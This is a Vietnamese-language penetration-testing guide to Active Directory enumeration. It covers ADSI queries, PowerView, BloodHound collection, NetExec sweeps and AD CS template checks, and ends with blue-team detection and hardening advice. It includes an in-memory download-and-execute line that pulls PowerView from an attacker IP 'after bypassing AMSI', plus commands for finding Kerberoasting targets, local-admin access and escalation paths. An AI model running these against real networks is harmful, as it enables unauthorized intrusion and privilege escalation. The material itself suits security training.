---
description: "Kỹ thuật liệt kê và trinh sát nội bộ Active Directory: Native LDAP/ADSI queries, PowerView, BloodHound/SharpHound, NetExec từ Linux và rà soát lỗ hổng AD CS."
---

# Active Directory Enumeration

Khác với trinh sát biên ngoài, trinh sát trong Active Directory không cần quét cổng ồ ạt vì mọi đối tượng (Users, Computers, Groups, GPOs, Trusts, SPNs, ACLs) đều được lưu tập trung trên Domain Controller và có thể truy vấn hợp pháp bằng bất kỳ tài khoản **Domain User** nào qua giao thức **LDAP**.

---

## 1. Trinh sát Thuần hệ thống (Native / Living-off-the-Land)

Sử dụng công cụ tích hợp sẵn của Windows và PowerShell `[adsisearcher]` để tránh tải công cụ bên thứ ba xuống máy nạn nhân:

```powershell
# 1. Xác định Domain hiện tại, Domain Controller và mối quan hệ Trust
nltest /dclist:corp.local
nltest /domain_trusts /all_trusts

# 2. Truy vấn thông tin bằng PowerShell ADSI (không cần cài module RSAT/ActiveDirectory)
([adsisearcher]"(objectCategory=user)").FindAll() | ForEach-Object { $_.Properties.samaccountname }
([adsisearcher]"(adminCount=1)").FindAll() | ForEach-Object { $_.Properties.samaccountname }

# 3. Tìm tài khoản có SPN (mục tiêu Kerberoasting) qua ADSI
([adsisearcher]"(&(objectCategory=user)(servicePrincipalName=*))").FindAll() | ForEach-Object {
    "$($_.Properties.samaccountname) -> $($_.Properties.serviceprincipalname)"
}
```

---

## 2. Liệt kê Chuyên sâu với PowerView

**PowerView** (nạp trực tiếp trên bộ nhớ qua `IEX`) giúp truy vấn nhanh các mối quan hệ phân quyền và xác định máy trạm mà tài khoản hiện tại có quyền quản trị cục bộ:

```powershell
# Nạp PowerView trên bộ nhớ (môi trường Lab / sau khi bypass AMSI)
IEX (New-Object Net.WebClient).DownloadString('[http://10.10.14.5/PowerView.ps1](http://10.10.14.5/PowerView.ps1)')

# Thông tin tổng quan Domain & Chính sách mật khẩu
Get-Domain
Get-DomainPolicyData | Select-Object -ExpandProperty SystemAccess

# Tìm các máy trong miền mà user hiện tại có quyền Local Admin
Find-LocalAdminAccess -Verbose

# Tìm các tài khoản có quyền chỉnh sửa (GenericAll, WriteDacl, ForceChangePassword) trên đối tượng khác
Find-InterestingDomainAcl -ResolveGUIDs | Where-Object { $_.IdentityReferenceName -match "Domain Users|Authenticated Users" }

# Liệt kê các máy chủ cấu hình Unconstrained / Constrained Delegation
Get-DomainComputer -Unconstrained
Get-DomainUser -TrustedToAuth
```

---

## 3. Lập đồ thị Đường dẫn Tấn công với BloodHound

**BloodHound** trực quan hóa toàn bộ các đường dẫn leo thang đặc quyền phức tạp thông qua quyền ACL/ACE, phiên đăng nhập (`HasSession`) và thành viên nhóm lồng nhau.

### 3.1. Thu thập dữ liệu (Collectors)

```powershell
# Từ máy Windows đã join domain (dùng SharpHound.exe)
.\SharpHound.exe -c All --zipfilename loot.zip

# Chế độ ít gây nhiễu hơn (chỉ truy vấn Domain Controller, không quét từng máy trạm)
.\SharpHound.exe -c DCOnly --zipfilename dconly.zip
```

```bash
# Thu thập từ xa từ máy tấn công Linux bằng bloodhound-python
bloodhound-python -d corp.local -u 'user' -p 'Password123' -ns 10.10.10.10 -c All --zip
```

### 3.2. Các Truy vấn Trọng tâm trên Giao diện BloodHound
* **Shortest Paths to Domain Admins:** Tìm đường ngắn nhất từ bất kỳ đối tượng nào tới nhóm `Domain Admins`.
* **Shortest Paths from Owned Principals:** Đánh dấu tài khoản vừa chiếm được là *Owned* và tìm mọi hướng mở rộng quyền từ tài khoản đó.
* **Find Principals with DCSync Rights:** Xác định các tài khoản/nhóm không phải Domain Admin nhưng vô tình được cấp quyền nhân bản dữ liệu AD.

---

## 4. Trinh sát Active Directory từ Máy Tấn công Linux (`NetExec`)

Khi đã có thông tin xác thực ban đầu hoặc kết nối trực tiếp vào mạng nội bộ từ máy Linux:

```bash
# Quét dải mạng nội bộ nhận diện Hostname, phiên bản OS và trạng thái SMB Signing
netexec smb 10.10.10.0/24

# Liệt kê người dùng, nhóm, chia sẻ SMB và kiểm tra chính sách mật khẩu
netexec smb 10.10.10.10 -u 'user' -p 'Password123' --users --groups --shares --pass-pol

# Kiểm tra tài khoản nào có quyền Local Admin trên toàn dải mạng (hiện chữ Pwn3d!)
netexec smb 10.10.10.0/24 -u 'admin_user' -p 'Password123'
netexec winrm 10.10.10.0/24 -u 'admin_user' -p 'Password123'

# Truy vấn LDAP trực tiếp bằng ldapsearch
ldapsearch -x -H ldap://10.10.10.10 -D "user@corp.local" -w 'Password123' -b "DC=corp,DC=local" "(objectClass=user)" sAMAccountName description
```

---

## 5. Rà soát Lỗ hổng Active Directory Certificate Services (AD CS)

Hệ thống cấp phát chứng chỉ nội bộ (**AD CS**) thường bị cấu hình sai quyền đăng ký mẫu chứng chỉ (**Certificate Templates**), cho phép leo thang thẳng lên Domain Admin:

```powershell
# Trên Windows dùng Certify.exe tìm các template tồn tại lỗ hổng (ESC1 - ESC8)
.\Certify.exe find /vulnerable
```

```bash
# Từ Linux dùng Certipy kiểm tra toàn bộ CA và Certificate Templates
certipy find -u 'user@corp.local' -p 'Password123' -dc-ip 10.10.10.10 -vulnerable -stdout
```

---

## Góc nhìn Phòng thủ (Blue Team Detection)
* **Dấu hiệu hành vi:**
  * Một máy trạm thực hiện hàng loạt truy vấn LDAP phức tạp (lọc `servicePrincipalName`, `adminCount=1`, `msDS-AllowedToDelegateTo`, `nTSecurityDescriptor`) trong thời gian ngắn.
  * Một nguồn duy nhất mở kết nối SMB/RPC (`port 445`, `135`) tới hàng chục/hàng trăm IP nội bộ liên tiếp để liệt kê phiên đăng nhập (`NetSessionEnum`).
* **Khắc phục:** Bật tính năng **LDAP Signing** và **LDAP Channel Binding**; áp dụng giới hạn quyền truy vấn phiên đăng nhập mạng (`NetCease` / hardening `Srvsvc` permissions); và rà soát định kỳ các đường dẫn leo thang bằng BloodHound/PingCastle.